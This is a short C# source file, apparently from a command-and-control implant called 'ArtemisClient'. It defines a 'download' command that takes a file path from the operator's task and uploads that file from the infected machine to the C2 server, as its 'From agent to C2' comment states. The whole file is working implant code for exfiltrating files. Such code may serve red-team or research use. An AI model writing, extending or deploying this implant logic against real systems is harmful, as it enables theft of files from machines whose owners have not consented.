using ArtemisClient.Common;
using ArtemisClient.Models;

namespace ArtemisClient.Commands;

public class Download : AgentCommand
{
    // From agent to C2
    public override string Name => "download";

    public override TaskResponse Execute(AgentTask task)
    {
        string result, path;

        if (task.Arguments is null || task.Arguments.Length == 0)
        {
            result = "Missing parameters";
        }
        else
        {
            path = task.Arguments[0];
            result = Utils.Uploadfile(path);
        }
        return Responses.TaskResponse(task.Id, result);
    }
}